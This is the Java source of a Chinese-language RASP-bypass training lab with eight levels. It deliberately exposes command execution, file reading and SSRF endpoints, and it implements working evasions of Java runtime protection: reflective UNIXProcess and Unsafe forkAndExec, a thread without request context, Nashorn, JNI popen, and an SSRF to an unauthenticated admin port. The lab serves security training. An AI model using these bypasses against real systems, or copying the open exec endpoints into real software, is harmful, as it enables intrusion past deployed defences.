package lab.app;

import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpHandler;
import com.sun.net.httpserver.HttpServer;
import lab.rasp.RaspGuard;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.IOException;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.lang.reflect.Constructor;
import java.lang.reflect.Field;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.nio.file.Files;
import java.nio.file.Paths;
import java.util.HashMap;
import java.util.Map;

/**
 * RASP 靶场 Web 应用（零第三方依赖，只用 JDK 自带的 com.sun.net.httpserver）。
 *
 * 启动方式：每关一个独立 JVM 进程，端口 8081~8088，各带不同的 -Drasp.* 参数，
 * 于是一个进程 = 一种 RASP 防护配置。这样每关能独立演示「hook 覆盖到哪一层」。
 *
 * 路由统一：
 *   GET  /                 关卡说明 + RASP 当前状态（JSON 片段）
 *   GET  /log              该关的 RASP 拦截日志（实证材料）
 *   POST /exec  api=xxx&cmd=...   命令执行类关卡
 *   POST /read  api=xxx&file=...  文件读取类关卡
 *   GET  /fetch?url=...    L8 的 SSRF 入口
 *
 * 每次业务请求进来都会调用 RaspGuard.markRequest()，把当前线程标记为请求线程。
 * 这是真实 RASP 的上下文基础，L4 的线程绕过正是针对这一点。
 */
public class LabServer {

    private static final int PORT = Integer.parseInt(System.getProperty("lab.port", "8081"));
    private static final int LEVEL = Integer.parseInt(System.getProperty("lab.level", "1"));
    private static String flag = "";

    public static void main(String[] args) throws Exception {
        // flag 在容器里是 /flag_l1 ... 宿主机挂载只读
        File f = new File("/flag_l" + LEVEL);
        if (f.exists()) flag = new String(Files.readAllBytes(f.toPath()), StandardCharsets.UTF_8).trim();

        HttpServer server = HttpServer.create(new InetSocketAddress("0.0.0.0", PORT), 0);
        server.createContext("/", new Router());
        server.setExecutor(java.util.concurrent.Executors.newFixedThreadPool(8));
        server.start();
        System.out.println("[lab] L" + LEVEL + " listening on " + PORT + " flag=" + flag);
    }

    // =====================================================================
    //  路由
    // =====================================================================
    static class Router implements HttpHandler {
        @Override
        public void handle(HttpExchange ex) throws IOException {
            RaspGuard.markRequest();
            String path = ex.getRequestURI().getPath();
            String query = ex.getRequestURI().getRawQuery();
            String method = ex.getRequestMethod();
            Map<String, String> params = new HashMap<String, String>();

            if ("POST".equals(method)) {
                String body = readAll(ex.getRequestBody());
                params = parseQuery(body);
            } else if (query != null) {
                params = parseQuery(query);
            }

            String out;
            if (path.equals("/log")) {
                out = page("L" + LEVEL + " RASP 日志",
                        "<p>当前配置：" + RaspGuard.statusJson() + "</p><pre>"
                        + esc(readLog("/tmp/rasp_l" + LEVEL + ".log")) + "</pre>"
                        + nav());
            } else if (path.equals("/exec")) {
                String api = d(params, "api", "runtime");
                String cmd = d(params, "cmd", "");
                out = page("L" + LEVEL + " 命令执行",
                        doExec(api, cmd) + nav());
            } else if (path.equals("/read")) {
                String api = d(params, "api", "fileinputstream");
                String file = d(params, "file", "");
                out = page("L" + LEVEL + " 文件读取",
                        doRead(api, file) + nav());
            } else if (path.equals("/fetch")) {
                String url = d(params, "url", "");
                out = page("L" + LEVEL + " SSRF",
                        doFetch(url) + nav());
            } else {
                out = page("L" + LEVEL + " · RASP 绕过靶场", intro() + nav());
            }

            byte[] b = out.getBytes(StandardCharsets.UTF_8);
            ex.getResponseHeaders().set("Content-Type", "text/html; charset=utf-8");
            ex.sendResponseHeaders(200, b.length);
            OutputStream os = ex.getResponseBody();
            os.write(b);
            os.close();
        }
    }

    // =====================================================================
    //  各关的业务入口 —— 每个 api=xxx 对应一种「执行路径」
    // =====================================================================

    /** 命令执行分发。每关只暴露该关需要的几种 API。 */
    private static String doExec(String api, String cmd) {
        if (cmd == null || cmd.trim().isEmpty())
            return box("warn", "请提供 cmd 参数");
        try {
            String result;
            if ("runtime".equals(api)) {
                // 路径①：最普通的 Runtime.exec —— 几乎所有 RASP 都会 hook
                result = execRuntime(cmd);
            } else if ("processbuilder".equals(api)) {
                // 路径②：等价 API ProcessBuilder —— 早期 RASP 常漏 hook
                result = execProcessBuilder(cmd);
            } else if ("reflect".equals(api)) {
                // 路径③：反射 UNIXProcess 构造器 —— 绕过只 hook 高层 API 的 RASP
                result = execReflectProcess(cmd);
            } else if ("unsafe".equals(api)) {
                // 路径④：Unsafe 分配对象 + 反射 native forkAndExec —— 连构造器都不走
                result = execUnsafeFork(cmd);
            } else if ("thread".equals(api)) {
                // 路径⑤：把命令丢进子线程 —— 子线程没有 request 上下文
                result = execInNewThread(cmd);
            } else if ("script".equals(api)) {
                // 路径⑥：Nashorn 脚本引擎发起 —— 调用栈来自 jdk.nashorn.*
                result = execViaScript(cmd);
            } else if ("jni".equals(api)) {
                // 路径⑦：JNI native popen —— C 层执行，Java 层完全看不见
                result = execViaJni(cmd);
            } else {
                return box("warn", "未知 api: " + esc(api));
            }
            return box(result.trim().isEmpty() ? "warn" : "ok",
                    "<b>api=" + esc(api) + "</b><br><pre>" + esc(result) + "</pre>");
        } catch (SecurityException se) {
            // RASP 拦下来的地方：异常从 RaspGuard.check() 抛出来
            return box("blocked", "<b>被 RASP 拦截</b><br>" + esc(se.getMessage())
                    + "<br><small>（看 <a href='/log'>日志</a> 确认是哪条规则）</small>");
        } catch (Throwable t) {
            return box("warn", "执行出错: " + esc(t.toString()));
        }
    }

    private static String doRead(String api, String file) {
        if (file == null || file.trim().isEmpty()) return box("warn", "请提供 file 参数");
        try {
            String result;
            if ("fileinputstream".equals(api)) {
                result = readByFis(file);
            } else if ("nio".equals(api)) {
                // 绕过：换用 java.nio.file.Files，未 hook
                result = new String(Files.readAllBytes(Paths.get(file)), StandardCharsets.UTF_8);
            } else if ("randomaccess".equals(api)) {
                // 绕过：换用 RandomAccessFile，未 hook
                result = readByRandomAccess(file);
            } else {
                return box("warn", "未知 api: " + esc(api));
            }
            return box("ok", "<b>api=" + esc(api) + "</b><br><pre>" + esc(result) + "</pre>");
        } catch (SecurityException se) {
            return box("blocked", "<b>被 RASP 拦截</b><br>" + esc(se.getMessage()));
        } catch (Throwable t) {
            return box("warn", "读取出错: " + esc(t.toString()));
        }
    }

    /** L8 的 SSRF：服务端发起请求，可读 file:// 也可打本地 RASP 管理端口。 */
    private static String doFetch(String url) {
        if (url == null || url.trim().isEmpty()) return box("warn", "请提供 url 参数");
        try {
            InputStream in = new URL(url).openStream();
            String s = readAll(in);
            return box("ok", "<b>fetch " + esc(url) + "</b><br><pre>" + esc(s) + "</pre>");
        } catch (Throwable t) {
            return box("warn", "fetch 出错: " + esc(t.toString()));
        }
    }

    // ---------------------------------------------------------------------
    //  执行路径①：Runtime.exec
    // ---------------------------------------------------------------------
    private static String execRuntime(String cmd) throws Exception {
        Process p = Runtime.getRuntime().exec(cmd);
        return readProcess(p);
    }

    // ---------------------------------------------------------------------
    //  执行路径②：ProcessBuilder.start
    // ---------------------------------------------------------------------
    private static String execProcessBuilder(String cmd) throws Exception {
        Process p = new ProcessBuilder(cmd.split("\\s+")).start();
        return readProcess(p);
    }

    // ---------------------------------------------------------------------
    //  执行路径③：反射 UNIXProcess 构造器
    //
    //  为什么不直接 new？因为 java.lang.UNIXProcess 是包私有类，编译期拿不到。
    //  反射可以在运行时绕过编译期访问检查。RASP 如果只 hook 了 Runtime.exec /
    //  ProcessBuilder.start 这两个「高层 API」，就不会看见这条路径。
    // ---------------------------------------------------------------------
    private static String execReflectProcess(String cmd) throws Exception {
        String[] argv = cmd.split("\\s+");
        Class<?> c = Class.forName("java.lang.UNIXProcess");
        Constructor<?> ctor = c.getDeclaredConstructors()[0];
        ctor.setAccessible(true);

        // 构造 UNIXProcess 需要的参数：prog 和 argBlock 都是 C 风格字符串（以 \0 结尾）
        byte[][] args = new byte[argv.length - 1][];
        int size = args.length;
        for (int i = 0; i < args.length; i++) {
            args[i] = (argv[i + 1] + "\0").getBytes();
            size += args[i].length;
        }
        byte[] argBlock = new byte[size];
        int pos = 0;
        for (byte[] a : args) {
            System.arraycopy(a, 0, argBlock, pos, a.length);
            pos += a.length;
        }

        Object proc = ctor.newInstance(
                cString(argv[0]),      // prog
                argBlock,              // argBlock
                args.length,           // argc
                null,                  // envBlock
                0,                     // envc
                null,                  // dir
                new int[]{-1, -1, -1}, // std_fds
                false                  // redirectErrorStream
        );
        Method getIn = c.getDeclaredMethod("getInputStream");
        // UNIXProcess 的 getInputStream 是 public 方法，但所属类是 package-private。
        // 不 setAccessible 的话，lab.app 包调用会报 "can not access a member with
        // modifiers public"（报错里的 public 指的是方法，迷惑性很强）。
        getIn.setAccessible(true);
        return readAll((InputStream) getIn.invoke(proc));
    }

    // ---------------------------------------------------------------------
    //  执行路径④：Unsafe.allocateInstance + 反射 native forkAndExec
    //
    //  这是 Java 层 RASP 的理论盲区：
    //    - Unsafe.allocateInstance 不调用构造器，绕开 <init> 上的 hook
    //    - forkAndExec 是 native 方法，没有字节码，ASM 根本插不进探针
    //  于是整条链路在 RASP 眼里「什么都没发生」。
    // ---------------------------------------------------------------------
    private static String execUnsafeFork(String cmd) throws Exception {
        String[] argv = cmd.split("\\s+");

        Field theUnsafe = Class.forName("sun.misc.Unsafe").getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Method allocateInstance = unsafe.getClass().getMethod("allocateInstance", Class.class);

        Class<?> c = Class.forName("java.lang.UNIXProcess");
        Object proc = allocateInstance.invoke(unsafe, c);

        byte[][] args = new byte[argv.length - 1][];
        int size = args.length;
        for (int i = 0; i < args.length; i++) {
            args[i] = (argv[i + 1] + "\0").getBytes();
            size += args[i].length;
        }
        byte[] argBlock = new byte[size];
        int pos = 0;
        for (byte[] a : args) {
            System.arraycopy(a, 0, argBlock, pos, a.length);
            pos += a.length;
        }

        // launchMechanism 是枚举，forkAndExec 第一个参数要它的 ordinal+1
        Field launchField = c.getDeclaredField("launchMechanism");
        Field helperField = c.getDeclaredField("helperpath");
        launchField.setAccessible(true);
        helperField.setAccessible(true);
        Object launch = launchField.get(proc);
        byte[] helper = (byte[]) helperField.get(proc);
        Method ordinal = launch.getClass().getMethod("ordinal");
        int mode = ((Integer) ordinal.invoke(launch)) + 1;

        Method fork = c.getDeclaredMethod("forkAndExec",
                int.class, byte[].class, byte[].class, byte[].class, int.class,
                byte[].class, int.class, byte[].class, int[].class, boolean.class);
        fork.setAccessible(true);
        int[] fds = new int[]{-1, -1, -1};
        fork.invoke(proc, mode, helper, cString(argv[0]), argBlock, args.length,
                null, 0, null, fds, false);

        Method initStreams = c.getDeclaredMethod("initStreams", int[].class);
        initStreams.setAccessible(true);
        initStreams.invoke(proc, fds);

        Method getIn = c.getDeclaredMethod("getInputStream");
        getIn.setAccessible(true);
        return readAll((InputStream) getIn.invoke(proc));
    }

    // ---------------------------------------------------------------------
    //  执行路径⑤：子线程执行 —— 打断 RASP 的请求上下文
    // ---------------------------------------------------------------------
    private static String execInNewThread(final String cmd) throws Exception {
        final String[] holder = new String[1];
        Thread t = new Thread(new Runnable() {
            @Override public void run() {
                try {
                    // 注意：这个新线程没有调用 markRequest()，RaspGuard 的 ThreadLocal
                    // 在这里是 false。只做「请求线程检查」的 RASP 就会放行。
                    holder[0] = execRuntime(cmd);
                } catch (Throwable e) {
                    holder[0] = "ERR: " + e;
                }
            }
        }, "attacker-worker");
        t.start();
        t.join(5000);
        return holder[0] == null ? "(timeout)" : holder[0];
    }

    // ---------------------------------------------------------------------
    //  执行路径⑥：Nashorn 脚本引擎 —— 调用栈来自 jdk.nashorn.*
    // ---------------------------------------------------------------------
    private static String execViaScript(String cmd) throws Exception {
        javax.script.ScriptEngineManager mgr = new javax.script.ScriptEngineManager();
        javax.script.ScriptEngine engine = mgr.getEngineByName("nashorn");
        if (engine == null) return "nashorn engine unavailable";
        engine.put("cmd", cmd);
        // JS 里拿到 Java 类再调用。RASP 若做「调用者包检查」，
        // 栈里出现的是 jdk.nashorn.internal.scripts.*，不在 lab.app. 里，于是放行。
        return String.valueOf(engine.eval(
                "var Runtime = Java.type('java.lang.Runtime');"
              + "var p = Runtime.getRuntime().exec(cmd);"
              + "var s = new java.util.Scanner(p.getInputStream()).useDelimiter('\\\\A');"
              + "s.hasNext() ? s.next() : ''"));
    }

    // ---------------------------------------------------------------------
    //  执行路径⑦：JNI native popen —— C 层执行
    // ---------------------------------------------------------------------
    private static native String nativePopen(String cmd);

    static {
        try {
            System.load("/opt/rasp/lib/libnativeexec.so");
        } catch (Throwable t) {
            System.err.println("[lab] JNI load failed: " + t);
        }
    }

    private static String execViaJni(String cmd) {
        return nativePopen(cmd);
    }

    // ---------------------------------------------------------------------
    //  文件读取路径
    // ---------------------------------------------------------------------
    private static String readByFis(String path) throws IOException {
        InputStream in = new FileInputStream(path);
        return readAll(in);
    }

    private static String readByRandomAccess(String path) throws IOException {
        java.io.RandomAccessFile raf = new java.io.RandomAccessFile(path, "r");
        byte[] buf = new byte[(int) raf.length()];
        raf.readFully(buf);
        raf.close();
        return new String(buf, StandardCharsets.UTF_8);
    }

    // =====================================================================
    //  工具方法
    // =====================================================================
    private static byte[] cString(String s) {
        byte[] b = s.getBytes();
        byte[] r = new byte[b.length + 1];
        System.arraycopy(b, 0, r, 0, b.length);
        return r; // 最后一位自然是 0
    }

    private static String readProcess(Process p) throws IOException {
        String out = readAll(p.getInputStream());
        String err = readAll(p.getErrorStream());
        return out.isEmpty() ? err : out;
    }

    private static String readAll(InputStream in) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        byte[] buf = new byte[4096];
        int n;
        while ((n = in.read(buf)) != -1) baos.write(buf, 0, n);
        in.close();
        return new String(baos.toByteArray(), StandardCharsets.UTF_8);
    }

    private static String readLog(String path) {
        try {
            return new String(Files.readAllBytes(Paths.get(path)), StandardCharsets.UTF_8);
        } catch (Exception e) {
            return "(暂无日志) " + e;
        }
    }

    private static String d(Map<String, String> m, String k, String def) {
        String v = m.get(k);
        return v == null ? def : v;
    }

    /** 手写一个极简 query 解析（url 解码 + 按 & 和 = 切）。 */
    private static Map<String, String> parseQuery(String q) {
        Map<String, String> m = new HashMap<String, String>();
        if (q == null) return m;
        for (String pair : q.split("&")) {
            int i = pair.indexOf('=');
            if (i < 0) continue;
            try {
                m.put(java.net.URLDecoder.decode(pair.substring(0, i), "UTF-8"),
                      java.net.URLDecoder.decode(pair.substring(i + 1), "UTF-8"));
            } catch (Exception ignored) {}
        }
        return m;
    }

    private static String esc(String s) {
        if (s == null) return "";
        return s.replace("&", "&amp;").replace("<", "&lt;")
                .replace(">", "&gt;").replace("\"", "&quot;");
    }

    private static String box(String cls, String html) {
        return "<div class='box " + cls + "'>" + html + "</div>";
    }

    private static String nav() {
        return "<p class='nav'><a href='/'>← 关卡首页</a> · <a href='/log'>查看 RASP 日志</a></p>";
    }

    /** 每关的说明页，让用户知道这一关暴露了哪些 api、RASP 开了哪些 hook。 */
    private static String intro() {
        StringBuilder sb = new StringBuilder();
        sb.append("<p>当前 RASP 配置：<code>").append(RaspGuard.statusJson()).append("</code></p>");
        switch (LEVEL) {
            case 1:
                sb.append("<p><b>弱点：只 hook 了 Runtime.exec。</b>换一个等价 API 即可绕过。</p>");
                sb.append("<p>可用 api：<code>runtime</code>、<code>processbuilder</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l1</code>。试试 <code>POST /exec</code> 传 <code>api=processbuilder&cmd=cat /flag_l1</code></p>");
                break;
            case 2:
                sb.append("<p><b>弱点：hook 了 Runtime.exec + ProcessBuilder.start，但没 hook 底层 UNIXProcess。</b></p>");
                sb.append("<p>可用 api：<code>runtime</code>、<code>processbuilder</code>、<code>reflect</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l2</code>。反射构造 UNIXProcess 绕过高层的两个 hook。</p>");
                break;
            case 3:
                sb.append("<p><b>弱点：连 UNIXProcess 构造器都 hook 了。</b>但 native 方法 forkAndExec 没有字节码，插不进探针。</p>");
                sb.append("<p>可用 api：<code>runtime</code>、<code>reflect</code>、<code>unsafe</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l3</code>。用 Unsafe.allocateInstance 跳过构造器，直接反射 forkAndExec。</p>");
                break;
            case 4:
                sb.append("<p><b>弱点：RASP 用「请求线程」上下文判断（mode=request-thread），只查被标记的请求线程。</b></p>");
                sb.append("<p>可用 api：<code>runtime</code>、<code>thread</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l4</code>。把 exec 丢进子线程，那个线程没有 request 标记。</p>");
                break;
            case 5:
                sb.append("<p><b>弱点：RASP 检查调用者是不是来自 lab.app. 业务包（mode=caller-check）。</b></p>");
                sb.append("<p>可用 api：<code>runtime</code>、<code>script</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l5</code>。用 Nashorn 脚本引擎发起，调用栈变成 jdk.nashorn.*。</p>");
                break;
            case 6:
                sb.append("<p><b>弱点：只 hook 了 FileInputStream 构造器。</b>文件读取还有很多等价 API。</p>");
                sb.append("<p>可用 api：<code>fileinputstream</code>、<code>nio</code>、<code>randomaccess</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l6</code>。换 NIO 或 RandomAccessFile。</p>");
                break;
            case 7:
                sb.append("<p><b>弱点：所有 Java 层命令 API 全 hook 了，调用栈也查。</b>但 JNI 在 C 层执行。</p>");
                sb.append("<p>可用 api：<code>runtime</code>、<code>jni</code></p>");
                sb.append("<p>目标：读取 <code>/flag_l7</code>。nativePopen 直接调 C 的 popen()，Java 层 RASP 全程失明。</p>");
                break;
            case 8:
                sb.append("<p><b>弱点：RASP 自己开了个无鉴权的本地管理端口 9998。</b>而应用有 SSRF。</p>");
                sb.append("<p>可用：<code>GET /fetch?url=...</code>、<code>POST /exec api=runtime</code></p>");
                sb.append("<p>目标：先用 SSRF 打 <code>http://127.0.0.1:9998/disable</code> 关掉 RASP，再任意 exec 读 <code>/flag_l8</code>。</p>");
                break;
            default:
                sb.append("<p>未知关卡</p>");
        }
        return sb.toString();
    }

    private static String page(String title, String body) {
        return "<!doctype html><html lang='zh-CN'><head><meta charset='utf-8'>"
                + "<title>" + esc(title) + "</title><style>"
                + "body{font-family:system-ui,sans-serif;max-width:860px;margin:32px auto;padding:0 20px;color:#222}"
                + "code,pre{background:#f4f4f7;padding:2px 6px;border-radius:4px}"
                + "pre{padding:12px;overflow:auto;white-space:pre-wrap;word-break:break-all}"
                + ".box{padding:14px 18px;border-radius:8px;margin:16px 0;border:1px solid #ddd}"
                + ".ok{background:#eaf7ee;border-color:#9bd3aa}.blocked{background:#fdeaea;border-color:#e59a9a}"
                + ".warn{background:#fff8e6;border-color:#e6cf8a}"
                + ".nav a{color:#345}\nli{margin:8px 0}"
                + "</style></head><body><h1>" + esc(title) + "</h1>"
                + body + "</body></html>";
    }
}
